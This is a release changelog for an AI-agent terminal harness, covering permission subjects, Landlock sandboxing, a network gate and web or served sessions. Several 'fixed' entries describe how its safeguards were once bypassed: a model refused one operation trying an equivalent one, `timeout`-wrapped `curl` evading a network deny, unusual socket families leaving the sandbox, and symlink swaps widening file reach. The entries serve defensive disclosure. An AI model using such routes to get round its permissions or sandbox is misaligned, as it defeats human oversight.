- **`fs` is judged by what a call does to the files: `fs:read` for `read`, `glob` and `grep`, and
  `fs:write` for `write` and `edit`.** Each operation was a subject of its own, so `--auto-deny
  fs:write` made the shell read-only and left `edit` changing files, and `--auto-deny fs:read` left
  `grep` printing them. `fs:edit`, `fs:grep` and `fs:glob` are refused where they are given, in a
  flag or a settings file, with the subject the operation is judged as now, and `/limit` has one row
  for reading and one for writing. A refused `fs:read` still lets `shell` read; the guide says that
  refusing `exec:run` is what keeps commands away from the files.
- **`context`, `setup` and `fork` are judged by what a call does, as `fs` is.** `context`'s twelve
  operations come under five subjects: `context:read` for `look`, `budget`, `request` and
  `search`; `context:move` for `elide`, `exclude` and `restore`, which change what of an item is
  sent and never what it says; `context:pin`, which keeps an item from the compactor;
  `context:note`; and `context:revise`. `undo` and `redo` need the four that change the context.
  `setup`'s four are `setup:read`, and `fork`'s `draft` and `ask` are both `fork:ask`. A refused
  `context:look` left `search` reading the items somebody had excluded. The old names are refused
  where they are given, with the subjects the operation is judged as now. A run that should only
  choose what goes into its requests is `--auto-allow context:read,context:move`. `fs:write`,
  `context:note` and `context:revise` start on the lower output limit; every other subject has an
  operation whose answer grows.
- **A setting that takes a list of things is named in the plural: `--sandbox-devices`,
  `--auto-allow-servers` and `--auto-deny-servers`**, flag and settings-file key together, with no
  aliases; the singular is refused. `Args` and `Settings` have `sandbox_devices`,
  `auto_allow_servers` and `auto_deny_servers` fields in their place.
- **`Careful::offers` takes the tool rather than its spec**, and asks it which of its actions need
  each subject, so a policy cannot be told what a tool declares without learning that too.
  `Setup::wire` calls it for every tool it installs.
- **Types only this crate builds are `#[non_exhaustive]`, so adding to them later is not a break.**
  The enums `Api`, `remote::protocol::Message`, `Command` and `Address`, `app::Speaker`, `Outcome`,
  `Tab` and `Overlay`, and `tools::Subject`: a `match` on one outside this crate needs a `_` arm.
  The structs `Settings`, `config::Compact`, `args::Filed`, `app::Stance`, `Entry`, `Reply`,
  `Anchor` and `When`, and `help::Section`, which a caller reads and does not build.
- **The paths `--sandbox-write` opens are `writable` everywhere they are held**, beside `readable`
  for `--sandbox-read`: `Setup::reachable` and the `extra` of `Reach`, `Shell` and `Sandbox` are
  renamed. `Sandbox::writable`, which said whether the working directory is writable, is
  `Sandbox::workdir_writable`.
- **`Reach` and `Shell` take their paths resolved, as `Setup::wire` gives them.** A path is used
  only while no link stands on the way to it, so one given through a link reaches nothing; see the
  fix below.
- **`Earlier::read` takes where the session numbers on from, beside the snapshot's path.** It is
  where the log is cut when the snapshot cannot be read; see the fix below.

### added

- **`Careful::actions_for`, `Careful::named_for` and `Careful::needed_by`** say which actions of a
  tool need a subject, as the tool told `Careful::offers`.

### changed

- Requires `nachalnik` 0.10.1, `nachalnik-mcp` 0.11 and `nachalnik-providers` 0.10.2. The
  runtime's `Event::is_progress` is how a served session tells the events it keeps only when asked
  from the rest; the bridge and the providers are the ones released beside it, with their fixes.
- **Wherever a subject is put to somebody deciding, the actions it covers are named beside it.**
  The question reads `[a] always, for fs:read (read, glob, grep)`, the permissions tab's row reads
  `fs:read  allow  fs: read, glob, grep`, `setup permissions` gives the model the same list, and a
  refusal by a rule names every action the rule refuses: a refusal by `context:move` names
  `elide`, `exclude`, `restore`, `undo` and `redo`. Without them, an `always` given to a `grep`
  allowed `read` with nothing saying so, and a model refused `elide` tried `exclude` next.
- **A headless run under `--on-ask deny` gives commands no network instead of asking about it.**
  A command that reached for the network was asked about and refused by the run, and the model was
  told this was one answer to one command and to say why it needed the network before trying again.
  With nobody there, it ran the same command into the same refusal. The network is now shut, as
  under `--auto-deny net:reach`, and the shell's description and the note on a refused command say
  so. `--on-ask allow` still asks and answers.
- **The `context` tool's operations that move items say twice, not three times, that `ids` and
  `select` do not go together.** The arguments' own descriptions still say it in both directions.

### fixed

- **A path opened up for the tools no longer reaches wherever a link put at its name points.** The
  working directory and the `--sandbox-write` and `--sandbox-read` paths were resolved again on
  every call and for every command. A command that renamed one it could write beside - a path
  beneath the working directory, or the working directory beneath a `--sandbox-write` path - and
  left a link in its place had `fs` and every later command reach wherever the link pointed,
  read-only or read-write as the path was. They are resolved once, when the session starts, and one
  with a link on the way to it is not reached; a command is told when one was left out. A path named
  through a link is opened up where the link pointed at the start, and `shell` names it that way.
- **`fs` refusing a path outside the reach names the same file in the working directory.** A
  model that guessed at a checkout's location, as `/workspace/AGENTS.md`, was told only that the
  path was outside the reach, and sent its next reads to the same wrong root. Where the path's end
  is in the working directory, the refusal now says to name it that way. It says so whether or not
  anything is at the refused path, so a refusal never tells what is there, and it names only what
  a walk of the working directory would show: nothing reached through a link or barred by a path
  rule.
- **`fs` no longer says whether a directory outside the reach exists.** A path that climbed with
  `..` out of a directory that is not there was refused as a climb that could not be checked, and
  one through a directory that is there as outside the reach, so the two refusals told them apart.
  Where it would land outside the reach, it is refused as outside the reach either way.
- **`--max-run-seconds` ends a run whose turn does not stop when it is interrupted.** The deadline
  interrupted the turn and then waited for it to end, so a tool that does not look at its interrupt
  kept the run going for as long as the tool ran. The run now leaves at the deadline after the same
  five-second wait a `/quit` gets, and says the turn was left.
- **Tool calls running side by side are counted apart on the trace.** One count of a call's output
  was begun again at every call's start, so with calls running together one call's bytes were
  added to another's line, under whichever tool spoke last. Each call has its own count and its own
  line now.
- **An `--mcp` server named with no command is refused by its spec.** The refusal said only that
  a server needs a command, so with several servers there was no telling which one was meant.
- **A context limit of 0 is said to be unknown to the model.** `0` is what an endpoint that does
  not know its limit says, and the screen already read it so. The `context` tool's `look`,
  `request` and `budget` gave it as a number - `budget` as "0% full, ~0 left" - and `setup`'s
  `model` said the model had 0 tokens of context.
- **A command's refusals are accounted for off the runtime's threads.** Judging the paths in its
  standard error can take seconds, and it ran on a worker of the async runtime; it runs on a
  blocking thread now.
- **A command's refusals are accounted for in a fifth of the time.** Whether any refusal names no
  path was worked out for every line of standard error, even where a refused path was named and the
  answer could not change the note. It is now asked only where nothing was named, and stops at the
  first path in a line rather than collecting them.
- **`--serve` accepts `[::ffff:127.0.0.1]` as loopback.** It checked the address without unmapping
  it from IPv6 first, so the loopback interface written that way was refused as reachable by
  anybody, while `--web` accepted it. A mapped address that is not loopback is still refused.
- **Writing the record no longer searches the log on every streamed fragment.** The session record
  and a headless run's records looked for new records on every event, under the lock every event
  waits on, and nearly always found none. They read the log's last number first now, as a served
  connection already did.
- **A box open over the screen is not folded again on every frame.** `/request`, `/payload` and the
  other boxes folded their whole text to the window on each key and tick, which for a long session's
  request took most of a frame while somebody scrolled it. The folded text is kept while the words
  and the width are the same.
- **A long session's chat no longer rewraps every line on every frame.** Only the model's answers
  were kept from one frame to the next; every turn's reasoning, every message and every result was
  wrapped again on each key and each tick, which in a long session with a reasoning model took most
  of the frame. Every line's rows are kept now, by how they were drawn and from what words.
- **A turn that ends as the wait for it runs out is taken in, not said to have been left.** Leaving
  a session waits a while for a running turn to stop, and where the turn's end arrived at the moment
  the wait ran out, either could be taken: the session then said the turn had been left, and a turn
  that failed was not reported as failing. The turn's end is taken first now.
- **A command does not inherit the request for the sandbox's report.**
  `KAMCHATKA_REPORT_CONFINEMENT` asks the confined child to say how much of the sandbox took, for
  the start-up probe. Exported in the person's environment, it reached every command, and the report
  went into the standard error the model reads. The `shell` tool takes it out of a command's
  environment now.
- **A command is not told a served session's ports are closed to it where they are not.** Below
  Linux 6.7 Landlock cannot close a TCP port, and a command was still described as having the ports
  a session is served on closed to it. They are named only where the kernel can close them now.
- **The events queued ahead of a turn's end are all taken in before it, past a lag.** Every loop
  reads the events still queued when a turn ends before the end itself, and stopped at the first
  sign the queue had dropped some: the events after it came in after the turn's end, out of order,
  and nothing said any had gone by. `app::queued` reads past it, and each loop says the lag as it
  does where it reads the stream.
- **A served session's own line too long for a client is said to be missed.** The program's lines,
  and the state said again to a client that reattaches, went out however long they were, while
  records, fragments and answers are held to what a client reads. A network question carries the
  command as the model wrote it, and a frame past the limit closes every client that gets it.
- **A message sent into a turn stopped before its calls ran waits for their results.** A stop that
  landed after the model's calls were decided and before they ran left the turn resting with them
  still to run, and a message typed during the turn went in between the calls and their results, a
  shape most APIs refuse. It waits for the results now, as it does for a turn stopped to ask.
- **A session asked to restart and to leave leaves.** A `/quit` or a `SIGTERM` that landed while a
  `/restart` was still stopping the turn set both, and the program started a new session instead of
  ending. `App::restarting` says which it is, and leaving wins, as `App::restart`'s documentation
  already said.
- **The shell advisor's answer is counted when a stop lands with it.** An answer that came back in
  the same moment as a `ctrl+c` could lose to the stop, and what it cost was then left out of what
  `--max-spend-tokens` charges. The answer is taken first now.
- **`--web`'s page draws a deeply nested answer instead of stopping.** A model's line with a few
  thousand `> ` - a few kilobytes it could be handed by anything it read - ran the page's markdown
  out of stack. A whole conversation is drawn when the page attaches, so the drawing stopped at that
  line, before a waiting permission question was shown. Quotes and lists nest 32 deep now, and what
  is deeper is drawn as it was written.
- **A command is not told "no TCP" where nothing refuses TCP.** On a kernel below Linux 6.7, whose
  Landlock has no TCP rights, and where the network gate could not be installed, a command with the
  network not allowed was described as having no TCP, while its TCP connections went through. The
  network is said to be reachable there now, which is what it is.
- **A command whose network attempt was answered under a signal is not left waiting.** The
  answer to a held `socket()` call, and the receive before it, give up with `EINTR` when a signal
  lands while another of the command's processes is being held. A lost answer left the command
  stuck until the call was stopped, and a lost receive made every later attempt fail as though
  the kernel had no sockets. Both are made again now.
- **The network gate holds `socketpair` as it holds `socket`.** A sandboxed command could make a
  pair of sockets of any family without being held. Most families refuse to make a pair, but
  `AF_TIPC` makes one, and a TIPC socket sends to any TIPC address, another machine's included.
- **A network program behind `timeout`, `sudo`, `sh -c` and the like is judged as the network.**
  Where the network gate does not hold, under `--no-sandbox` or on a kernel that cannot hold a
  call, a command was judged by its first word alone, so `timeout 30 curl …` ran with `net:reach`
  denied while `curl …` was refused. A program that runs the one after it is now looked past.
- **`--serve` says when a socket it could not make private is left behind.** If the socket's
  permissions could not be set to `0600`, it was removed and the error said so, but a failed removal
  was dropped. The socket then stayed with the umask's permissions while the error said nothing of
  it. The error now says it is still there and has to be removed.
- **`y` on a compaction question waits for a command still out.** Taken while a served client's
  `/models` was out, the pass replaced the listing, and whatever the listing came back with was
  dropped without a word. The question now stays until the other command is back, and says so.
- **`--max-spend-tokens` says when the shell advisor reports less than its answers cost.** An
  answer with no usage, or only half of it, added that much less to the total and said nothing,
  while an endpoint's response with no usage is said once. The advisor's is said once too now.
- **A served client's `/copy` says it was not copied.** It said the item went to the clipboard,
  but nothing hands a client's text to a terminal: a headless served session kept it, and one
  with a screen would have put it on that screen's clipboard. It now says why and points at `?N`.
- **Nothing goes in between decided calls and their results.** With a turn's calls decided and
  none of them run, `/note`, `/attach` and a typed message went into the context between the calls
  and their results, a shape most APIs refuse. They wait or are refused there now, as they are
  while a turn runs or a question is open.
- **A permission error that names no path is said to maybe be the sandbox, whatever else failed.**
  One refused path the session could reach, such as `/etc/shadow`, silenced the note for every
  other refusal in the same output, including one that named no path and may have been the
  confinement. Each line that names no path is judged on its own now.
- **`shell` counts the output it did not keep in the bytes the command wrote.** Output that is not
  UTF-8 grows threefold on the way to text, and the count of what was not kept was taken from the
  text, so a command writing such bytes was said to have written more than it did. Both streams
  count what was read now.
- **A wrong-typed tool argument is quoted back cut short.** A refusal of a number, a yes-or-no or
  a text argument quoted the model's value whole, so a long string passed in the wrong place went
  into the context, the record and every save as its own error. It is cut to 200 characters now,
  with its size.
- **A command whose processes outlive being killed at the end of a session is said to be still
  running.** Everything found was named as stopped, whether or not the `SIGKILL` took. What is
  still there half a second after it is now named as still running instead.
- **`fs` refuses a path that became a link inside the working directory after it was checked.**
  The open refused a link that led out of the directory but followed one that stayed in it, so a
  directory swapped for a relative link to protected files beside it was read without their rules
  being asked. Any link met at the open is refused now, as SECURITY.md says.
- **A `../` path rule catches a link that climbs out of the working directory.** A link's target
  was matched as the absolute path it resolved to, which has no `..` in it, so `up ->
  ../elsewhere/plan.txt` was read where `../elsewhere/plan.txt` was refused. A target is matched,
  and named, as the working directory reaches it now.
- **A rule that refuses a call, set while its question waits, is kept when the question is
  answered.** The answer was taken as given: `always` set the new refusal back to `allow`, and a
  `yes` ran a call the policy now refused. The call is refused instead, and the session says why.
- **The session record is not written where somebody else could move its directory.** The
  directory was checked once and then written into by name. In a temporary directory where others
  can rename things, somebody could put a directory of their own at that name after the check.
  Recording is refused there now, and says to set `TMPDIR` or use `--no-record`.
- **A log that runs past a snapshot that can no longer be read is still cut where it should be.**
  On a resume the log beside the snapshot is read up to where the snapshot ends, read from the
  snapshot file again. A file that would not parse was taken as no end, and every record past it
  came in as this session's. Where the session numbers on from is used instead.
- **`-r` reserves the identifier of every call a lost turn made.** A log that runs past its
  snapshot has its call identifiers reserved, so the resumed session does not hand them out again.
  Only calls that were requested were counted, so a call to an unknown tool, or one whose arguments
  did not parse, could be reused. Every call the log names is reserved now.
- **`log` still says which records are missing a resume later.** Records a killed run wrote past its
  snapshot are left out of the resumed session's log, and `log` said so, but it only looked where
  the earlier records end and the session's own begin. The next resume copies that log forward, so
  the gap is then in the middle, and `log` did not mention it. It reports every gap in the log now.

### security

- **The binaries are built with `rustls-webpki` 0.103.16 and `webpki-root-certs` 1.0.10**, which
  refuse certificate paths through emSign intermediates whose private keys are now known
  (RUSTSEC-2026-0382, RUSTSEC-2026-0383). Neither is a dependency of this crate's own, so only the
  lock file moves; a build of the published crate takes them with `cargo update`.

## [0.21.0] - 2026-10-18

### breaking

- **`qr` is behind the `webui` feature**, like the page whose address it encodes. A build without
  `webui` never has an address to draw, so the module was compiled for nothing there. It is still
  in the default build.
- **The `/` search over the panes is behind the `tui` feature**, with the keys that open it:
  `app::Search`, `App::search` and `app::when`, the local clock the trace pane is drawn and
  searched by. Without a screen there is no box to type into, so a headless or served build no
  longer compiles `nucleo-matcher` or reads the local time zone at startup.
- **`Args` and `Settings` have a `send_reasoning` field**, for `--send-reasoning` below, so a
  struct literal of either needs it.

### added

- **`--send-reasoning`** (`"send-reasoning"` in a settings file) sends each of the model's turns
  back with the thinking that produced it, as `reasoning`, with `--api chat-completions`. Some
  models refuse every request after their first tool call without it, so a session with one of
  them failed at its second request. Off by default, since most endpoints refuse a field they do
  not know and the thinking costs its tokens on every request. In the library,
  `endpoint::connect_with` is `endpoint::connect` with the switch.

### changed

- Requires `nachalnik-providers` 0.10.1. Its `OpenAiCompatible::send_reasoning` is
  `--send-reasoning`.
- **Two runtime workers rather than one per core.** What they run waits on the network, and the
  file tools already work on the blocking pool. On glibc, each worker kept memory of its own: on a
  32-core machine a long session's peak drops from about 55MB to 40MB, and an idle screen session
  runs 4 threads instead of 34.

### removed

- **`examples/system1_assisted_compaction`**, which had a System One model choose what to drop
  from a full context. The program doesn't compact that way and isn't meant to, and an example of
  it suggested otherwise. The `advise` feature stays, for `shell-advisor` and for library users
  of `endpoint::advise`.

### fixed

- **The network gate holds every socket that can leave the machine, not only the internet's.** It
  held `AF_INET`, `AF_INET6`, `AF_SMC` and `AF_RDS` and let every other family through, so a
  command under a shut network could open `AF_RXRPC` and send a UDP datagram to any address, or
  open `AF_VSOCK` and reach the host from inside a virtual machine. It now lets through only unix
  and netlink sockets, and holds the rest like an internet socket.
- **A connection to `--web` that sends nothing no longer holds a file descriptor for good.** The
  request is read before the key is checked, with no time limit and no limit on how many
  connections could be waiting, so a device on the network without the key could open connections
  until the process ran out of descriptors, and then the session could not write its record or
  start a command. A connection now has 10 seconds to send its request and at most 64 may wait at
  once. Running out of descriptors is said once and waited out, as `--serve` already did, rather
  than reported on every attempt as fast as the loop could go.
- **A reconcile that could not write its snapshot can be written again.** Where the log had already
  been put in place, it was left there, and a second try refused the path because something was
  already there. The log is now taken back out with the rest.

## [0.20.0] - 2026-10-14

### breaking

- **`sandbox::make_scratch` returns a `Scratch`**, the directory held open beside its path, and
  `confine` and `confine_saying` take one rather than a path, so that the rule is built from the
  directory that was made; see the fix below.
- **Settings say what they do.** Several flags, and the settings-file keys named after them, were
  one word that left out what was limited, in what unit, or what an allow was for. They are
  renamed, with no aliases, so a settings file or a script using an old name is refused until it is
  updated:

  | was | is now |
  |---|---|
  | `--gemini`, `--anthropic`, `--responses` | `--api gemini`, `--api anthropic`, `--api responses`; `chat-completions` unless given |
  | `--system` | `--system-prompt`; `-s` is unchanged |
  | `--requests` | `--max-requests-per-turn` |
  | `--parallel` | `--parallel-tool-calls` |
  | `--allow`, `--deny` | `--auto-allow`, `--auto-deny` |
  | `--allow-server`, `--deny-server` | `--auto-allow-server`, `--auto-deny-server` |
  | `--deadline` | `--max-run-seconds` |
  | `--spend` | `--max-spend-tokens` |
  | `--compact` | `--compact-context-at` |
  | `--forget-truncated` | `--discard-cut-off-output` |
  | `--advise` | `--rate-shell-commands` |
  | `--send-oversized` | `--send-oversized-requests` |
  | `--sandbox-allow` | `--sandbox-write` |

  Each settings key is its flag without the `--`, as before: `"api": "gemini"`, `"auto-allow"`,
  `"max-run-seconds"`. `--api` is one setting where three switches could name two dialects at once,
  which had to be refused after the fact. In the library, `Args` and `Settings` have the new names
  as fields and `config::Api` is new; `wiring::Setup` is unchanged. `/requests` and `/spend` keep
  their names.
- **A session is recorded in a directory whose name is not UTF-8.** The record's names were built
  from how the temporary directory displays, which puts a replacement character where the bytes
  are not UTF-8, so under such a `$TMPDIR` they named a directory that was not there and the
  session was not recorded. The paths are `Path`s now: `Recorded::log` and `Recorded::state` are
  `PathBuf`s, `Recorder::log` and `Recorder::state` return `&Path`, and `App::write_session` takes
  two `&Path`s.
- **The tools can be offered flat.** `introspect::install` takes a `tools::Layout`, and `Shell` and
  `wiring::Setup` have a `layout` field, which is `Layout::Wrapped` unless `--flat-tool-arguments`
  says otherwise.

### added

- **`remote::server::{apply_event, apply_outcome, apply_arrival, released}` and
  `remote::Serving::answered`**, what a loop that owns the `App` does with the kernel's events, the
  end of a turn, a connection and a client's command. Public because the terminal's loop in the
  binary and `remote::Server::run` both call them, which is what keeps a drawn session and a served
  one saying the same things.

- **A QR code of the `--web` address.** It is printed under the address at startup where stdout
  is a terminal, shown in a panel as the session starts where the page is on the network and a
  screen covers what was printed, and shown again by the new `/web`. The encoder is the
  program's own, and the code is drawn white on black whatever the terminal's colours.
- **`/requests`** shows how many requests one turn sends before it pauses, and `/requests N`
  changes it while the session runs, from the next request on; `0` is no limit, as for
  `--max-requests-per-turn`. It could only be set at startup, so raising it meant a restart.
- **`--mcp-timeout-seconds`**, and `mcp-timeout-seconds` in a settings file, is how many seconds a
  call to an MCP server's tool may wait for its answer before it is given up on, saying which
  server: ten minutes unless given, and `0` waits as long as the server takes. A server that hung,
  or answered with something the protocol library dropped, held the turn until it was interrupted.
- **`--max-silence-seconds`**, and `max-silence-seconds` in a settings file, is how many seconds the
  model's answer may say nothing before the request is given up on - before its first word, or
  between two. It was a fixed 150, which a free endpoint under load can outlast with a request it
  then answers.

- **`--flat-tool-arguments`**, and `flat-tool-arguments` in a settings file, offers this program's
  own tools with every argument at the top level of a call, beside `action`, rather than inside one
  `call` object. A model whose own call format is a flat list of keys and values can slip back into
  it partway through the nested object, and the call cannot be read; offered flat, it has nothing
  nested to slip inside. Off by default, since the flat schema says which arguments belong to which
  operation only in their descriptions. A refusal tells a model offered flat to write its arguments
  at the top level, never inside `call`.

### changed

- Requires `nachalnik` 0.10, `nachalnik-mcp` 0.10 and `nachalnik-providers` 0.10. The runtime's
  `Kernel::with_items` is how a session's setup goes in, `set_states` how the model's walking back
  a change is one undo, `set_call_ceiling` the 64 calls, `set_max_requests_per_turn` `/requests`,
  `set_default_tool_output_limit` the limits held to a small model's window, and `Tool::unparsed`
  with `tool.unparsed` how a call that did not parse is answered and shown; the bridge's
  `Server::answering_within` is `--mcp-timeout-seconds` and its `LARGEST_IMAGE` the picture limit;
  the providers' `Dialect::set_patience` is `--max-silence-seconds`.

- **A call whose arguments did not parse is answered before anything is asked about it.** The
  kernel answers it, naming the tool and the call and saying where the JSON broke, and each tool
  here adds how to write it where that was measured to help: a line break in a string, the action
  written bare. Nothing is said about backslashes, since models told to double one doubled it in
  the value too. The call goes back to the model with no arguments, so the
  `_unparsed` wrapper it used to see, and copy, is gone; `log` shows the text under `tool.unparsed`.
- **A resumed session's record is the whole session, and the `log` tool reads it as one log.** `-r`
  reads the record beside the snapshot once, up to where the snapshot was taken, and the record
  this session writes - as it goes and with `/save` - begins with it, so one hop back is always
  enough however often a session was resumed. The `log` tool reads those records and this
  session's own as one log, and says where a killed run's records past its snapshot are missing.
  `--check` names those as missing before a resume. A record written by an earlier version begins
  at its own resume, and so does what is carried from it.
- **A drawn session and a served one say the same things the same way.** A client that fails to
  connect is a note in both, where it was an error when served, and events that went by too fast
  are said in one sentence pointing at the records, where the screen named `/save`.
- **The `--web` key is eight hex digits rather than 32,** so that it can be typed on a phone. A
  hundred wrong keys close the page to everybody for a minute, which is said where the person will
  read it, and keeps 32 bits out of reach of a device on the network guessing at it.
- **An address without the `--web` key is told what to open.** The page answered such a request
  with a sentence about "the address the program printed, key and all". It now says the key is
  missing, shows the shape of the address with this page's host and port, and points at the QR
  code and `/web`.
- **A session runs at most 64 of one answer's tool calls.** A model caught repeating itself could
  answer with thousands, every one run and recorded. The rest are answered as not run, saying to
  ask for them in the next answer.
- **Output limits are held to a small model's context window.** Until `/limit` sets one, a call's
  output is cut at a tenth of the window, at about four bytes a token, where that is under the
  row's own limit: a read, a command's output, a search, a look at the context alike. On a
  14,000-token window one read was over 8,000 tokens, and two in a turn left no room for the
  model's next call, so its request was refused. The window followed is the model in use, through
  `/model`. A tool with no row of its own, such as an MCP server's, is held to the same window,
  from 32,000 bytes down.
- **`fs write` makes the directories a new file goes in.** Writing into a directory that was not
  there was refused, and a session with `exec` denied could not make one at all. The directories
  are made inside the reach and nowhere else, one at a time beneath where the path was allowed and
  refusing a link, as the file itself is opened; a path outside the reach is refused before
  anything is made.
- **A call to one of this program's own tools whose arguments cannot be read is not asked
  about.** The question showed the raw wrapper, which nobody can judge, and a yes only led to the
  tool refusing the call. It goes to the tool now, which says what is wrong and runs nothing. A
  refusal by rule still refuses it, and a tool from an MCP server is still asked about.
- **`--auto-allow-server` for a server this run does not start is said rather than refused.** Which
  servers run is up to the command line, so a settings file allowing the usual ones was refused
  whenever `--mcp` left one out. It is taken now, and said at startup and in each session; the
  allow grants nothing. `--auto-deny-server` for one is still refused, since it is most likely a
  misspelling that leaves the server it meant to the question.
- **An allow for a file name a broader rule still asks about or refuses stops the session.** Every
  path rule that matches a call is consulted and the strictest wins, so `--auto-allow .env` beside
  the default `.env*: ask` changed nothing and was taken without a word. It is refused now, naming
  the rule that decides, which is the one to allow instead.
- **`/spend` says the figure is this session's since it was started or resumed.** It said "this
  run", and `/restart` starts a fresh session in the same process with its own count, so a run
  piping `/restart` was told one run's total and held to each session's. The ceiling stays a
  session's, and the sentence now says so, along with the resume that starts the count over.

### fixed

- **`/undo` in a fresh session leaves its setup alone.** `--system-prompt` and each `-f` file were
  an undo step each, so the first `/undo` before anybody had typed anything took the system
  instruction away, and the second the file. A fresh session is built with them now, so there is
  nothing to undo until something happens; a resumed one still adds them as it always did.
- **The model walking back one of its changes is one undo for the person.** A change whose items
  came from several states was put back with one move per state, and each was an undo of its own.
- **Two forks of one turn under `--parallel-tool-calls` compare their copies in the order they took
  them.** With a call writing to the context between the two copies, the later copy could reach the
  comparison first, find nobody before it, and leave the earlier one finding nothing the later did
  not have - and both said they were the same context.
- **A call nobody can be asked about is refused as the standing rule it is.** Under `--on-ask
  deny`, a call the rules ask about was asked and answered `deny` by the run, and the model was told
  it had been refused once, by a person, and that a different approach might be allowed - though the
  run refuses that call, and every call the same rule asks about, until it ends. Under
  `--no-sandbox` that included every command whose name `net:reach` matches. The policy refuses such
  a call itself now, naming the rule that would have asked, and the run's line says the same.
- **A confined command's temporary directory is granted as it was made.** Its rule was built from
  its path, opened again when the ruleset was built, so where the session's own `$TMPDIR` is inside
  what its commands may write, a job an earlier command left running could swap the new directory
  for a link in between, and the command would be granted writing wherever the link led. The
  directory is opened, refusing a link, as soon as it is made, and granted by that.
- **`--connect` to something that closes the connection without a word is refused at once.** A
  first connection closed before the session said anything was taken for a session that dropped,
  so a port held by something that is not a session was attached to again for a minute, and the
  run ended saying the session had 0 records when this client last saw it, which it never did.
- **A picture from an MCP server reaches the model.** A tool's output limit measured it with the
  text beside it, and at megabytes of base64 a screenshot was over any limit text is held to, so
  the model was shown `[image/png, …]` and a note that bytes were cut in its place. A picture up to
  what the bridge carries is kept whole now, and only the text around it is cut.
- **The web page and `--connect` show the same token figure as the terminal.** The status line
  shows what the next request is expected to cost anchored on what the provider charged for the
  last one, while the page added up the counter's raw estimate for itself, and `--connect` printed
  that estimate too. On a context the counter is wrong about, the two drifted apart by its whole
  error. A projection carries the status line's figure now as `Attached::expected`, which a
  session from before it leaves out and a client then reads as the estimate.
- **The model can undo after a resume what it changed before one.** The history the `context`
  tool's `undo` walks was kept in memory alone, so a resumed session had nothing for the model to
  undo, and an exclusion it had made came back only by `restore`. A snapshot now carries it,
  written into the snapshot's file under `kamchatka-context-history` beside the session, and `-r`
  reads it back; an entry read back leaves alone an item changed since, as a live one does.
- **A client that falls behind the session's own lines is told where the session stands.** `Busy`,
  `Model` and `Reaching` are said only when they change, and a client more than 256 lines behind was
  told only how many it missed, so a piped `--connect` could wait for a `busy: false` that went
  past, or miss a network question. It is sent all three again after the lag, as a resume is.
- **An attach refused for a projection too long to send leaves the attached client attached.** The
  newcomer was seated before the size was checked, so the client there before was let go, the
  newcomer was then refused, and nobody had the session. The newcomer is seated only with a
  projection it can be sent.
- **An attachment named as a picture that does not start as one is said when it goes in.** A
  `.png` holding text went out as `image/png`, and the endpoint refused that request and every one
  after it with a sentence naming no item. A PNG, JPEG, GIF or WebP whose first bytes are not that
  format's is now said when it is attached, with the `/exclude` that takes it out. It still goes in
  as asked: the type is the person's claim.
- **Another page in an old browser cannot take a `--web` session.** The page refused other pages
  by `Origin` and `Sec-Fetch-Site`, and a browser that sent neither let another site's image or
  no-cors fetch open its stream and take the session from the tab that had it. Every route is now
  beneath a random key in the page's address, which is printed at startup, and a request without it
  is refused. The address to open is the one printed, key and all.
- **A headless run refused for length by an endpoint that publishes no limit stops sending.** The
  refusal stood only while the context was over the published limit, and with none published it
  never was, so every message after it was sent and refused in turn. It is measured against the
  size of the request that was refused now, and the messages after it are passed over until the
  context is smaller, saying so.
- **A run stopped by a deadline or a signal after its last turn failed leaves with the stop's
  status.** It left with `1`, since only the failure was read, so a script telling a timeout from a
  failure by the status was told the failure. It leaves with `124`, `129`, `130` or `143` now, and
  the failure is still said on standard error.
- **A command that stops itself is ended and says so.** `kill -STOP $$`, or a `SIGTSTP` to the
  command's group, left the call waiting for output that never came, until the turn was
  interrupted or a headless run's `--max-run-seconds` ended it. The status line now says the command
  stopped itself, with which signal, and was ended, and what it had said by then is kept.
- **A confined command is told its `$TMPDIR` is writable.** Every command has a temporary
  directory of its own that it may write in even where the working directory is read-only, and
  neither the `shell` tool's description nor the sandbox line said so, so a model in a read-only
  session knew of nowhere it could write. Both name it now.
- **A command's temporary directory is private from the moment it is made.** It was made under
  the umask and narrowed to `0700` after, so another account could open it in between and list
  what the command put there through that handle.
- **An address with a password in it is kept from a command even when it is not text.** The
  address variables were read with `env::var`, which answers a value that is not UTF-8 as no value,
  so such a `KAMCHATKA_SYSTEM1_BASE_URL` with a `user:password@` stayed in every command's
  environment. They are read as the endpoint reads them now, with what is not text replaced.
- **A permission error where the session reads only is blamed on the confinement only as a
  write.** Such a path is held for reading and running as well, so running a script there that has
  no execute bit is refused by its own mode, with the same error - and the note said the
  confinement refused it, and to ask for it to be opened up. It now says so only of a write.
- **`--serve` calls a socket stale only when nothing listens on it.** A socket whose connect
  failed for any reason was called one a killed session left, with "remove it", so one another
  account owns, which refuses the connect whether or not a session is behind it, was offered up for
  removal. Only a refused connection is called stale now; any other failure is named as it is.
- **`--check` names a call finished after its turn left it unfinished.** A log that finishes a
  call after a `turn.unfinished` named it was reported as finishing a call that "had already
  finished", which it never had. The finding now names the record that said the turn left it
  unfinished.

- **A refusal says when `call` arrived as text that does not parse.** A call whose `call` was a
  string that is not a JSON object, which is what a model's own call markup leaking into its
  arguments arrives as, was refused by the policy as one that named no operation, and the
  parse error the tool would have given was never read. The refusal now says what is wrong with
  the text, shows where, and asks for `call` as an object.

- **A refusal says when `action` is an operation with more written after it.** A model whose own
  call format is a list of keys and values can write the next argument into `action`, as
  `read<arg_key>from</arg_key><arg_value>658`, even when offered the tools flat. Told only that
  this is not an operation, it sent the same call again and again. The refusal now names the
  operation, shows what came after it, and asks for `action` as the operation alone.

- **A compaction does not drop short exchanges for the screenshots in them.** A picture is priced
  at nothing, and one the pass was eliding was credited with its marker as freed when it went
  with its exchange instead. A few short questions with screenshots in them then read as worth
  the summary their going leaves, and the request grew by that summary.

- **A refusal under a root named in `/dev` is not blamed on the confinement.** `--sandbox-write`
  and `--sandbox-read` are granted under `/dev` as anywhere else, but `shell` judged a path there
  by the named devices alone. A command refused a terminal under an allowed `/dev/pts` was told
  the path was outside what the session reaches, when the terminal's own permissions refused it.

- **`shell` says how a refused name lookup reads.** A command the network gate refused was said to
  have had its sockets refused with `Permission denied` and its name lookups refused "the same
  way". A lookup fails as `Temporary failure in name resolution`, which is what the note is there
  to explain, and it says so now.

- **`grep` and `glob` say when a link leads to a directory they did not search.** The walk
  follows no links, which is right for one into the directory being searched, since its files are
  reached by their own names. A link out of it to somewhere else in reach was passed over without
  a word, so a search of `docs` holding `docs/src -> ../src` said `no matches` with nothing
  skipped. It is counted now, with a line saying to search that directory by its own path.

- **A permission question says why the advisor could not rate it.** The reason was cut to its
